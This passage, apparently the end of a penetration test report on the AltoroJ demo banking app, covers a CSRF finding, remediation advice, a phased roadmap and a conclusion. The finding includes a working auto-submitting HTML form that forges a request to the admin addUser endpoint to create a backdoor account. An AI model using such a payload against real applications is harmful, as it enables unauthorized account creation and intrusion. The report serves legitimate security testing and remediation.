The following CSRF proof-of-concept HTML, generated via Burp Suite Professional's "Generate CSRF PoC" feature from the captured `addUser` request, was hosted and opened in the same browser session as an authenticated, non-administrative user:

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="http://127.0.0.1:8082/altoromutual/admin/addUser" method="POST">
      <input type="hidden" name="firstname" value="A1" />
      <input type="hidden" name="lastname" value="B1" />
      <input type="hidden" name="username" value="tomcat32" />
      <input type="hidden" name="password1" value="123" />
      <input type="hidden" name="password2" value="123" />
      <input type="hidden" name="add" value="Add&#32;User" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Result:** Upon loading this page, the form auto-submitted via the embedded script with no further user interaction. The browser automatically attached the active `JSESSIONID` session cookie to the cross-origin request, and the server processed it as a legitimate action. A new user account (`tomcat32`) was successfully created — confirmed by subsequently reviewing the application's user list.

This confirms that:

- The endpoint performs no validation of a CSRF token.
- The `JSESSIONID` cookie is sent automatically on cross-origin requests, consistent with the absence of a `SameSite` attribute confirmed in the related `addAccount` CSRF finding.
- The endpoint performs no validation of the `Origin` or `Referer` headers.
- No re-authentication or confirmation step is required before this privileged action executes.

#### Impact

- An attacker who can induce **any** logged-in user — not only an administrator — to visit an attacker-controlled page can silently provision a new, fully functional backdoor account in the application, without that user's knowledge or any visible page transition.
- Combined with the confirmed Broken Access Control finding, this means the practical attack surface for planting a persistent backdoor account spans the entire user base of the application, not merely compromised or tricked administrator sessions.
- Because the new account's `ROLE` is hardcoded to `'user'` server-side (confirmed via source code review of `DBUtil.addUser()`), this specific CSRF chain does not allow direct creation of a new administrator account — the resulting backdoor account is limited to standard-user privileges, which can then independently be leveraged against other vulnerable `/admin/*` endpoints due to the same underlying Broken Access Control flaw.
- This finding further demonstrates that the lack of CSRF protection is not isolated to a single administrative function but is systemic across the `AdminServlet`-handled endpoints (`addAccount`, `addUser`), indicating the same remediation must be applied uniformly rather than patched endpoint-by-endpoint.

#### Remediation

- Implement anti-CSRF tokens (synchronizer token pattern) on the `addUser` form and validate the token server-side on every request, consistently with the remediation recommended for `addAccount`.
- Set the `SameSite` attribute on the `JSESSIONID` session cookie to `Strict` or `Lax` (currently absent) — a single fix at the cookie-issuance layer remediates this vector across all affected endpoints simultaneously.
- Validate the `Origin` and/or `Referer` header server-side as a defense-in-depth measure for all state-changing `/admin/*` requests.
- Apply CSRF protections centrally (e.g., via the same servlet filter recommended for fixing the `web.xml` authorization defect) rather than on a per-endpoint basis, given that this same gap has now been confirmed on two independent administrative functions.
- Remediating the underlying Broken Access Control defect (correcting the `AdminFilter` mapping in `web.xml`) does not independently fix this CSRF vulnerability — both must be addressed, as an attacker with CSRF capability could otherwise still forge requests from an **administrator's** session even after authorization is correctly enforced.

---

</ol>

## 9. Remediation Roadmap

To systematically reduce risk across the application, remediation efforts should follow a phased, risk-driven schedule:

- **Phase 1 — Immediate Containment (0–7 Days | Critical Findings):**
  - Fix the URL-pattern typo (`/adimn/*` to `/admin/*`) in `web.xml` and enforce centralized, role-based access control across all `/admin/*` endpoints (F-021, F-031).
  - Replace dynamic SQL string concatenation with parameterized `PreparedStatement` queries in authentication, transfer, and administrative modules (F-010, F-025, F-030).
  - Enforce server-side account ownership validation on transfers and implement database-level locking (`SELECT ... FOR UPDATE`) to prevent double-spending race conditions (F-003, F-005).

- **Phase 2 — High-Priority Fixes (8–30 Days | High Findings):**
  - Implement per-session anti-CSRF tokens, `SameSite=Strict/Lax` session cookies, and `Origin`/`Referer` validation across all state-changing endpoints (F-002, F-020, F-026, F-032).
  - Apply context-aware HTML output encoding (e.g., OWASP Java Encoder) across all JSP views to eliminate stored and reflected XSS vectors (F-014, F-022, F-029).
  - Enforce object-level authorization checks on `showAccount` and `changePassword` endpoints, and remediate remaining SQL injection points (F-007, F-015, F-016, F-018, F-024).

- **Phase 3 — Defense-in-Depth & Hardening (31–60 Days | Medium & Low Findings):**
  - Implement login rate limiting, account lockout mechanisms, strong password policies, and session invalidation upon password changes or logout (F-006, F-011, F-012, F-023, F-027, F-028).
  - Suppress verbose stack traces and database error messages in HTTP responses, mask credit card numbers, and enforce strict numeric input validation using `BigDecimal` (F-001, F-004, F-008, F-009, F-013, F-017, F-019).
  - Integrate automated security regression tests into the CI/CD pipeline to verify all patches prior to closure.

## 10. Conclusion

This assessment identified and confirmed 32 security vulnerabilities within the AltoroJ web application across authentication, authorization, session management, input validation, and business logic controls. Addressing the systemic root causes—specifically missing server-side access controls, unparameterized SQL queries, and lack of output encoding—will substantially improve the application's overall security posture. All remediated components should undergo formal retesting and automated regression validation before deployment.


## 11. Appendices

### Appendix A: References

- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [MITRE CWE](https://cwe.mitre.org/)
- [FIRST CVSS v4.0](https://www.first.org/cvss/v4.0/)

---

**End of Report**
